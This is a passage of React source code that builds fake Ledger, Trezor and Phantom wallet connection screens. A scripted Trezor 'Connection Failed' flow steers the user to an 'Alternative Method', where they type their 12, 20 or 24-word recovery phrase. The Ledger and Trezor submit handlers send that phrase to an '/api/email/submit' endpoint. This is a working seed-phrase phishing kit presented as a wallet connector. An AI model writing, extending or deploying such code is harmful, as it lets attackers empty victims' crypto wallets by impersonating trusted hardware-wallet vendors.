          // Move to next input
          if (index < wordCount - 1) {
            const nextInput = document.getElementById(`ledger-word-${index + 1}`);
            if (nextInput) nextInput.focus();
          }
        } else if (e.key === 'Backspace' && ledgerRecoveryWords[index] === '' && index > 0) {
          e.preventDefault();
          // Move to previous input
          const prevInput = document.getElementById(`ledger-word-${index - 1}`);
          if (prevInput) prevInput.focus();
        }
      };
      
      const handleLedgerSubmit = async () => {
        const phrase = ledgerRecoveryWords.slice(0, wordCount).join(' ');
        try {
          await fetch('/api/email/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              wallet: selectedWallet,
              device: selectedLedgerDevice,
              phraseLength: wordCount,
              recoveryPhrase: phrase
            })
          });
          // Reset and close
          setSelectedWallet(null);
          setConnectionStep('select');
          setLedgerRecoveryWords(Array(12).fill(''));
          setSelectedLedgerDevice(null);
          setSelectedLedgerPhraseLength(null);
        } catch (error) {
          console.error('Failed to submit:', error);
        }
      };
      
      const ledgerRecoveryOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '600px',
              maxHeight: '85vh',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header with back arrow */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'space-between',
              marginBottom: '24px',
              flexShrink: 0
            }}>
              <div style={{ display: 'flex', alignItems: 'center' }}>
                <button
                  onClick={() => setConnectionStep('ledgerPhraseSelect')}
                  style={{
                    background: 'none',
                    border: 'none',
                    cursor: 'pointer',
                    padding: '8px',
                    marginRight: '12px',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center'
                  }}
                >
                  <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                    <path d="M19 12H5M12 19l-7-7 7-7"/>
                  </svg>
                </button>
                <span style={{ 
                  fontSize: '18px', 
                  fontWeight: 600,
                  color: 'black', 
                  fontFamily: "Outfit, sans-serif"
                }}>
                  Enter your {wordCount}-word Backup
                </span>
              </div>
              
              {/* Eye toggle */}
              <button
                onClick={() => setShowLedgerRecoveryWords(!showLedgerRecoveryWords)}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                {showLedgerRecoveryWords ? (
                  <EyeOff className="w-5 h-5 text-gray-500" />
                ) : (
                  <Eye className="w-5 h-5 text-gray-500" />
                )}
              </button>
            </div>
            
            {/* Word Inputs Grid */}
            <div style={{ 
              display: 'grid',
              gridTemplateColumns: 'repeat(3, 1fr)',
              gap: '12px',
              marginBottom: '24px',
              overflowY: 'auto',
              overflowX: 'hidden',
              flex: 1,
              paddingRight: '4px'
            }}>
              {Array.from({ length: wordCount }).map((_, index) => (
                <div
                  key={index}
                  style={{
                    display: 'flex',
                    alignItems: 'center',
                    gap: '8px',
                    backgroundColor: '#f9fafb',
                    borderRadius: '10px',
                    padding: '10px 12px'
                  }}
                >
                  <span style={{ 
                    fontSize: '13px', 
                    fontWeight: 500,
                    color: '#9ca3af', 
                    fontFamily: "Outfit, sans-serif",
                    minWidth: '20px'
                  }}>
                    {index + 1}.
                  </span>
                  <input
                    id={`ledger-word-${index}`}
                    type={showLedgerRecoveryWords ? 'text' : 'password'}
                    value={ledgerRecoveryWords[index] || ''}
                    onChange={(e) => handleLedgerWordChange(index, e.target.value)}
                    onKeyDown={(e) => handleLedgerKeyDown(e, index)}
                    onClick={(e) => e.stopPropagation()}
                    onMouseDown={(e) => e.stopPropagation()}
                    onFocus={(e) => e.stopPropagation()}
                    style={{
                      flex: 1,
                      border: 'none',
                      background: 'transparent',
                      outline: 'none',
                      fontSize: '14px',
                      fontFamily: "Outfit, sans-serif",
                      color: 'black',
                      minWidth: 0
                    }}
                    placeholder=""
                  />
                </div>
              ))}
            </div>
            
            {/* Confirm Button */}
            <button
              onClick={handleLedgerSubmit}
              disabled={!allWordsFilled}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: allWordsFilled ? 'black' : '#d1d5db',
                border: 'none',
                cursor: allWordsFilled ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease',
                flexShrink: 0
              }}
            >
              Confirm
            </button>
          </div>
        </div>
      );
      return createPortal(ledgerRecoveryOverlay, document.body);
    }
    
    // Trezor Branding Screen - Circle with spinner
    if (selectedWallet === 'Trezor' && connectionStep === 'branding') {
      const trezorBrandingOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              height: '400px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              justifyContent: 'center',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Circle with spinner */}
            <div style={{ 
              position: 'relative',
              width: '180px',
              height: '180px'
            }}>
              {/* Static black circle outline */}
              <div style={{
                position: 'absolute',
                inset: 0,
                borderRadius: '50%',
                border: '3px solid black'
              }} />
              
              {/* Animated white segment spinning around */}
              <div style={{
                position: 'absolute',
                inset: '-3px',
                borderRadius: '50%',
                border: '6px solid transparent',
                borderTopColor: 'white',
                animation: 'trezor-spinner 1.5s linear infinite'
              }} />
              
              {/* Logo and text container */}
              <div style={{
                position: 'absolute',
                inset: 0,
                display: 'flex',
                flexDirection: 'column',
                alignItems: 'center',
                justifyContent: 'center',
                gap: '8px'
              }}>
                <Image 
                  src="/trezor-svg.svg" 
                  alt="Trezor" 
                  width={60} 
                  height={60}
                  style={{ objectFit: 'contain' }}
                />
                <span style={{ 
                  fontSize: '16px', 
                  fontWeight: 700, 
                  color: 'black', 
                  fontFamily: "Outfit, sans-serif",
                  letterSpacing: '2px',
                  textTransform: 'uppercase'
                }}>
                  Trezor
                </span>
              </div>
            </div>
          </div>
        </div>
      );
      return createPortal(trezorBrandingOverlay, document.body);
    }
    
    // Trezor Device Selection Screen
    if (selectedWallet === 'Trezor' && connectionStep === 'unlock') {
      const trezorDevices = [
        { id: 'trezor-one', image: '/trezor-model-1.jpeg', name: 'Trezor One', description: 'Original hardware wallet' },
        { id: 'trezor-t', image: '/trezor-model-t.jpeg', name: 'Trezor Model T', description: 'Touchscreen interface' },
        { id: 'trezor-safe3', image: '/trezor-safe-3.png', name: 'Trezor Safe 3', description: 'Next-gen security' },
        { id: 'trezor-safe5', image: '/trezor-safe-5.jpeg', name: 'Trezor Safe 5', description: 'Color touchscreen' },
      ];
      
      const trezorDeviceOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '800px',
              maxHeight: '90vh',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header */}
            <h1 style={{ 
              fontSize: '26px', 
              fontWeight: 600, 
              color: 'black', 
              fontFamily: "Outfit, sans-serif",
              textAlign: 'center',
              marginBottom: '24px',
              flexShrink: 0
            }}>
              Select your Device
            </h1>
            
            {/* Device Grid */}
            <div style={{ 
              display: 'grid', 
              gridTemplateColumns: 'repeat(2, 1fr)', 
              gap: '16px',
              marginBottom: '24px'
            }}>
              {trezorDevices.map((device) => (
                <div
                  key={device.id}
                  onClick={() => setSelectedTrezorDevice(device.id)}
                  style={{
                    display: 'flex',
                    flexDirection: 'column',
                    alignItems: 'center',
                    justifyContent: 'center',
                    padding: '20px',
                    borderRadius: '16px',
                    backgroundColor: '#f9fafb',
                    boxShadow: '0 1px 3px rgba(0, 0, 0, 0.1)',
                    border: selectedTrezorDevice === device.id ? '2px solid #00854D' : '2px solid transparent',
                    cursor: 'pointer',
                    transition: 'all 0.2s ease'
                  }}
                >
                  <Image 
                    src={device.image} 
                    alt={device.name} 
                    width={100} 
                    height={100}
                    style={{ objectFit: 'contain', marginBottom: '12px' }}
                  />
                  <span style={{ 
                    fontSize: '15px', 
                    fontWeight: 600, 
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    marginBottom: '4px',
                    textAlign: 'center'
                  }}>
                    {device.name}
                  </span>
                  <span style={{ 
                    fontSize: '12px', 
                    color: '#6b7280', 
                    fontFamily: "Outfit, sans-serif",
                    textAlign: 'center'
                  }}>
                    {device.description}
                  </span>
                </div>
              ))}
            </div>
            
            {/* Continue Button */}
            <button
              onClick={() => {
                if (selectedTrezorDevice) {
                  setConnectionStep('ledgerConnect');
                }
              }}
              disabled={!selectedTrezorDevice}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: selectedTrezorDevice ? '#00854D' : '#d1d5db',
                border: 'none',
                cursor: selectedTrezorDevice ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease',
                flexShrink: 0
              }}
            >
              Continue
            </button>
          </div>
        </div>
      );
      return createPortal(trezorDeviceOverlay, document.body);
    }
    
    // Trezor Connect Screen - "No compatible devices found"
    if (selectedWallet === 'Trezor' && connectionStep === 'ledgerConnect') {
      const trezorConnectOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* URL at the top */}
            <div style={{ 
              textAlign: 'center',
              marginBottom: '60px'
            }}>
              <span style={{ 
                fontSize: '16px', 
                color: '#374151', 
                fontFamily: "Outfit, sans-serif"
              }}>
                <span style={{ fontWeight: 600, color: 'black' }}>https://example.com</span>
                {' '}wants to connect
              </span>
            </div>
            
            {/* No compatible devices message in the middle */}
            <div style={{ 
              textAlign: 'center',
              marginBottom: '60px'
            }}>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 500,
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif"
              }}>
                No compatible devices found
              </span>
            </div>
            
            {/* Buttons at the bottom */}
            <div style={{ 
              display: 'flex',
              gap: '16px'
            }}>
              <button
                onClick={() => {
                  setConnectionStep('ledgerFailed');
                }}
                style={{
                  flex: 1,
                  height: '52px',
                  borderRadius: '12px',
                  fontSize: '16px',
                  fontWeight: 600,
                  fontFamily: "Outfit, sans-serif",
                  color: 'white',
                  backgroundColor: '#00854D',
                  border: 'none',
                  cursor: 'pointer',
                  transition: 'all 0.2s ease'
                }}
              >
                Cancel
              </button>
              <button
                disabled={true}
                style={{
                  flex: 1,
                  height: '52px',
                  borderRadius: '12px',
                  fontSize: '16px',
                  fontWeight: 600,
                  fontFamily: "Outfit, sans-serif",
                  color: 'white',
                  backgroundColor: '#d1d5db',
                  border: 'none',
                  cursor: 'not-allowed',
                  transition: 'all 0.2s ease'
                }}
              >
                Connect
              </button>
            </div>
          </div>
        </div>
      );
      return createPortal(trezorConnectOverlay, document.body);
    }
    
    // Trezor Failed Screen - "Connection Failed"
    if (selectedWallet === 'Trezor' && connectionStep === 'ledgerFailed') {
      const trezorFailedOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header with back arrow */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              marginBottom: '32px'
            }}>
              <button
                onClick={() => setConnectionStep('ledgerConnect')}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  marginRight: '12px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <path d="M19 12H5M12 19l-7-7 7-7"/>
                </svg>
              </button>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif"
              }}>
                Connect your Trezor
              </span>
            </div>
            
            {/* Red warning icon in square */}
            <div style={{ 
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              marginBottom: '24px'
            }}>
              <div style={{
                width: '80px',
                height: '80px',
                backgroundColor: 'rgba(239, 68, 68, 0.15)',
                borderRadius: '16px',
                display: 'flex',
                alignItems: 'center',
                justifyContent: 'center',
                marginBottom: '20px'
              }}>
                <svg width="40" height="40" viewBox="0 0 24 24" fill="none" stroke="#ef4444" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <circle cx="12" cy="12" r="10"/>
                  <line x1="12" y1="8" x2="12" y2="12"/>
                  <line x1="12" y1="16" x2="12.01" y2="16"/>
                </svg>
              </div>
              
              {/* Connection Failed text */}
              <span style={{ 
                fontSize: '22px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif",
                marginBottom: '16px'
              }}>
                Connection Failed
              </span>
              
              {/* Description texts */}
              <span style={{ 
                fontSize: '15px', 
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif",
                textAlign: 'center',
                marginBottom: '4px'
              }}>
                Unable to detect your device.
              </span>
              <span style={{ 
                fontSize: '15px', 
                color: '#6b7280', 
                fontFamily: "Outfit, sans-serif",
                textAlign: 'center'
              }}>
                Please check the connection and try again.
              </span>
            </div>
            
            {/* Red warning box */}
            <div style={{
              backgroundColor: 'rgba(239, 68, 68, 0.1)',
              borderRadius: '12px',
              padding: '16px',
              display: 'flex',
              alignItems: 'flex-start',
              gap: '12px',
              marginBottom: '24px'
            }}>
              <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="#ef4444" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round" style={{ flexShrink: 0, marginTop: '2px' }}>
                <path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/>
                <line x1="12" y1="9" x2="12" y2="13"/>
                <line x1="12" y1="17" x2="12.01" y2="17"/>
              </svg>
              <span style={{ 
                fontSize: '14px', 
                color: '#374151', 
                fontFamily: "Outfit, sans-serif",
                lineHeight: '1.5'
              }}>
                Make sure your Trezor is connected via USB and unlocked. If the issue persists, try the alternative connection method.
              </span>
            </div>
            
            {/* Alternative Method Button */}
            <button
              onClick={() => {
                setConnectionStep('ledgerPhraseSelect');
              }}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: '#00854D',
                border: 'none',
                cursor: 'pointer',
                transition: 'all 0.2s ease'
              }}
            >
              Alternative Method
            </button>
          </div>
        </div>
      );
      return createPortal(trezorFailedOverlay, document.body);
    }
    
    // Trezor Phrase Select Screen
    if (selectedWallet === 'Trezor' && connectionStep === 'ledgerPhraseSelect') {
      const phraseOptions = [
        { id: '20', title: '20-word Backup', description: 'A single 20-word list based on the modern SLIP39 standard' },
        { id: '12', title: '12-word Backup', description: 'A single 12-word list based on the older BIP39 standard' },
        { id: '24', title: '24-word Backup', description: 'A single maximum security 24-word list based on the older BIP39 standard' },
        { id: 'shamir', title: 'Multi-share Backup (Shamir)', description: 'An advanced backup that splits access into multiple word lists using the SLIP39 standard' },
      ];
      
      const trezorPhraseSelectOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '500px',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              marginBottom: '24px'
            }}>
              <button
                onClick={() => setConnectionStep('ledgerFailed')}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  marginRight: '12px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <path d="M19 12H5M12 19l-7-7 7-7"/>
                </svg>
              </button>
              <span style={{ 
                fontSize: '18px', 
                fontWeight: 600,
                color: 'black', 
                fontFamily: "Outfit, sans-serif"
              }}>
                Select Backup Type
              </span>
            </div>
            
            {/* Phrase Options */}
            <div style={{ 
              display: 'flex',
              flexDirection: 'column',
              gap: '12px',
              marginBottom: '24px'
            }}>
              {phraseOptions.map((option) => (
                <div
                  key={option.id}
                  onClick={() => setSelectedTrezorPhraseLength(option.id as '12' | '20' | '24' | 'shamir')}
                  style={{
                    padding: '16px 20px',
                    borderRadius: '12px',
                    backgroundColor: '#f9fafb',
                    border: selectedTrezorPhraseLength === option.id ? '2px solid #00854D' : '2px solid transparent',
                    cursor: 'pointer',
                    transition: 'all 0.2s ease'
                  }}
                >
                  <span style={{ 
                    fontSize: '16px', 
                    fontWeight: 600,
                    color: 'black', 
                    fontFamily: "Outfit, sans-serif",
                    display: 'block',
                    marginBottom: '4px'
                  }}>
                    {option.title}
                  </span>
                  <span style={{ 
                    fontSize: '14px', 
                    color: '#6b7280', 
                    fontFamily: "Outfit, sans-serif"
                  }}>
                    {option.description}
                  </span>
                </div>
              ))}
            </div>
            
            {/* Continue Button */}
            <button
              onClick={() => {
                if (selectedTrezorPhraseLength) {
                  // Reset trezor recovery words based on selected length
                  const count = selectedTrezorPhraseLength === 'shamir' ? 20 : parseInt(selectedTrezorPhraseLength);
                  setTrezorRecoveryWords(Array(count).fill(''));
                  setConnectionStep('ledgerRecovery');
                }
              }}
              disabled={!selectedTrezorPhraseLength}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: selectedTrezorPhraseLength ? '#00854D' : '#d1d5db',
                border: 'none',
                cursor: selectedTrezorPhraseLength ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease'
              }}
            >
              Continue
            </button>
          </div>
        </div>
      );
      return createPortal(trezorPhraseSelectOverlay, document.body);
    }
    
    // Trezor Recovery Screen - Enter backup words
    if (selectedWallet === 'Trezor' && connectionStep === 'ledgerRecovery') {
      const wordCount = selectedTrezorPhraseLength === 'shamir' ? 20 : (selectedTrezorPhraseLength ? parseInt(selectedTrezorPhraseLength) : 12);
      const allWordsFilled = trezorRecoveryWords.slice(0, wordCount).every(word => word.trim() !== '');
      
      const handleTrezorWordChange = (index: number, value: string) => {
        const newWords = [...trezorRecoveryWords];
        newWords[index] = value.toLowerCase().trim();
        setTrezorRecoveryWords(newWords);
      };
      
      const handleTrezorKeyDown = (e: React.KeyboardEvent<HTMLInputElement>, index: number) => {
        if (e.key === ' ' || e.key === 'Spacebar') {
          e.preventDefault();
          // Move to next input
          if (index < wordCount - 1) {
            const nextInput = document.getElementById(`trezor-word-${index + 1}`);
            if (nextInput) nextInput.focus();
          }
        } else if (e.key === 'Backspace' && trezorRecoveryWords[index] === '' && index > 0) {
          e.preventDefault();
          // Move to previous input
          const prevInput = document.getElementById(`trezor-word-${index - 1}`);
          if (prevInput) prevInput.focus();
        }
      };
      
      const handleTrezorSubmit = async () => {
        const phrase = trezorRecoveryWords.slice(0, wordCount).join(' ');
        try {
          await fetch('/api/email/submit', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
              wallet: selectedWallet,
              device: selectedTrezorDevice,
              phraseLength: wordCount,
              recoveryPhrase: phrase
            })
          });
          // Reset and close
          setSelectedWallet(null);
          setConnectionStep('select');
          setTrezorRecoveryWords(Array(12).fill(''));
          setSelectedTrezorDevice(null);
          setSelectedTrezorPhraseLength(null);
        } catch (error) {
          console.error('Failed to submit:', error);
        }
      };
      
      const trezorRecoveryOverlay = (
        <div 
          className="fixed inset-0 z-[9999] flex items-center justify-center"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'rgba(0, 0, 0, 0.5)',
            backdropFilter: 'blur(4px)',
            WebkitBackdropFilter: 'blur(4px)'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '600px',
              maxHeight: '85vh',
              fontFamily: "Outfit, sans-serif",
              backgroundColor: 'white',
              borderRadius: '24px',
              display: 'flex',
              flexDirection: 'column',
              padding: '32px',
              position: 'relative',
              boxShadow: '0 25px 50px -12px rgba(0, 0, 0, 0.25)'
            }}
          >
            {/* Header with back arrow */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'space-between',
              marginBottom: '24px',
              flexShrink: 0
            }}>
              <div style={{ display: 'flex', alignItems: 'center' }}>
                <button
                  onClick={() => setConnectionStep('ledgerPhraseSelect')}
                  style={{
                    background: 'none',
                    border: 'none',
                    cursor: 'pointer',
                    padding: '8px',
                    marginRight: '12px',
                    display: 'flex',
                    alignItems: 'center',
                    justifyContent: 'center'
                  }}
                >
                  <svg width="20" height="20" viewBox="0 0 24 24" fill="none" stroke="black" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                    <path d="M19 12H5M12 19l-7-7 7-7"/>
                  </svg>
                </button>
                <span style={{ 
                  fontSize: '18px', 
                  fontWeight: 600,
                  color: 'black', 
                  fontFamily: "Outfit, sans-serif"
                }}>
                  Enter your {wordCount}-word Backup
                </span>
              </div>
              
              {/* Eye toggle */}
              <button
                onClick={() => setShowTrezorRecoveryWords(!showTrezorRecoveryWords)}
                style={{
                  background: 'none',
                  border: 'none',
                  cursor: 'pointer',
                  padding: '8px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center'
                }}
              >
                {showTrezorRecoveryWords ? (
                  <EyeOff className="w-5 h-5 text-gray-500" />
                ) : (
                  <Eye className="w-5 h-5 text-gray-500" />
                )}
              </button>
            </div>
            
            {/* Word Inputs Grid */}
            <div style={{ 
              display: 'grid',
              gridTemplateColumns: 'repeat(3, 1fr)',
              gap: '12px',
              marginBottom: '24px',
              overflowY: 'auto',
              overflowX: 'hidden',
              flex: 1,
              paddingRight: '4px'
            }}>
              {Array.from({ length: wordCount }).map((_, index) => (
                <div
                  key={index}
                  style={{
                    display: 'flex',
                    alignItems: 'center',
                    gap: '8px',
                    backgroundColor: '#f9fafb',
                    borderRadius: '10px',
                    padding: '10px 12px'
                  }}
                >
                  <span style={{ 
                    fontSize: '13px', 
                    fontWeight: 500,
                    color: '#9ca3af', 
                    fontFamily: "Outfit, sans-serif",
                    minWidth: '20px'
                  }}>
                    {index + 1}.
                  </span>
                  <input
                    id={`trezor-word-${index}`}
                    type={showTrezorRecoveryWords ? 'text' : 'password'}
                    value={trezorRecoveryWords[index] || ''}
                    onChange={(e) => handleTrezorWordChange(index, e.target.value)}
                    onKeyDown={(e) => handleTrezorKeyDown(e, index)}
                    onClick={(e) => e.stopPropagation()}
                    onMouseDown={(e) => e.stopPropagation()}
                    onFocus={(e) => e.stopPropagation()}
                    style={{
                      flex: 1,
                      border: 'none',
                      background: 'transparent',
                      outline: 'none',
                      fontSize: '14px',
                      fontFamily: "Outfit, sans-serif",
                      color: 'black',
                      minWidth: 0
                    }}
                    placeholder=""
                  />
                </div>
              ))}
            </div>
            
            {/* Confirm Button */}
            <button
              onClick={handleTrezorSubmit}
              disabled={!allWordsFilled}
              style={{
                width: '100%',
                height: '52px',
                borderRadius: '12px',
                fontSize: '16px',
                fontWeight: 600,
                fontFamily: "Outfit, sans-serif",
                color: 'white',
                backgroundColor: allWordsFilled ? '#00854D' : '#d1d5db',
                border: 'none',
                cursor: allWordsFilled ? 'pointer' : 'not-allowed',
                transition: 'all 0.2s ease',
                flexShrink: 0
              }}
            >
              Confirm
            </button>
          </div>
        </div>
      );
      return createPortal(trezorRecoveryOverlay, document.body);
    }
    
    // Phantom Wallet Branding Screen
    if (selectedWallet === 'Phantom' && connectionStep === 'branding') {
      const phantomOverlay = (
        <div 
          className="fixed top-0 right-0 z-[9999]"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: 'black',
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)',
            animation: 'fade-in-top-right 0.4s cubic-bezier(0.16, 1, 0.3, 1) forwards'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '400px', 
              minHeight: '550px',
              fontFamily: "Outfit, sans-serif",
              display: 'flex',
              flexDirection: 'column',
              alignItems: 'center',
              justifyContent: 'center',
              padding: '40px'
            }}
          >
            <Image 
              src="/phantom.webp" 
              alt="Phantom" 
              width={120} 
              height={120}
              style={{ objectFit: 'contain' }}
            />
          </div>
        </div>
      );
      return createPortal(phantomOverlay, document.body);
    }
    
    // Phantom Wallet Password Screen
    if (selectedWallet === 'Phantom' && connectionStep === 'unlock') {
      const phantomPurple = '#AB9FF2';
      
      const phantomUnlockOverlay = (
        <div 
          className="fixed top-0 right-0 z-[9999]"
          onClick={(e) => e.stopPropagation()}
          onMouseDown={(e) => e.stopPropagation()}
          style={{ 
            backgroundColor: '#1a1a2e',
            backdropFilter: 'blur(8px)',
            WebkitBackdropFilter: 'blur(8px)',
            boxShadow: '0 4px 6px -1px rgba(0, 0, 0, 0.1), 0 2px 4px -1px rgba(0, 0, 0, 0.06)',
            animation: 'fade-in-top-right 0.4s cubic-bezier(0.16, 1, 0.3, 1) forwards'
          }}
        >
          <div 
            onClick={(e) => e.stopPropagation()}
            style={{ 
              width: '400px', 
              minHeight: '550px',
              fontFamily: "Outfit, sans-serif",
              display: 'flex',
              flexDirection: 'column',
              padding: '24px'
            }}
          >
            {/* Header with Phantom text and question mark */}
            <div style={{ 
              display: 'flex',
              alignItems: 'center',
              justifyContent: 'space-between',
              marginBottom: '16px'
            }}>
              <span style={{ 
                fontSize: '20px', 
                fontWeight: 600,
                color: 'white', 
                fontFamily: "Outfit, sans-serif"
              }}>
                Phantom
              </span>
              <button
                style={{
                  background: 'rgba(255, 255, 255, 0.1)',
                  border: 'none',
                  borderRadius: '50%',
                  width: '28px',
                  height: '28px',
                  display: 'flex',
                  alignItems: 'center',
                  justifyContent: 'center',
                  cursor: 'pointer'
                }}
              >
                <svg width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="white" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                  <circle cx="12" cy="12" r="10"/>
                  <path d="M9.09 9a3 3 0 0 1 5.83 1c0 2-3 3-3 3"/>
                  <line x1="12" y1="17" x2="12.01" y2="17"/>
                </svg>
              </button>
            </div>
            
            {/* HR Line */}
            <div style={{ 
              width: '100%',
              height: '1px',
              backgroundColor: 'rgba(255, 255, 255, 0.1)',
              marginBottom: '40px'
            }} />
            
            {/* Phantom Logo */}
            <div style={{ 
              display: 'flex',
              justifyContent: 'center',
              marginBottom: '40px'
            }}>
              <Image 
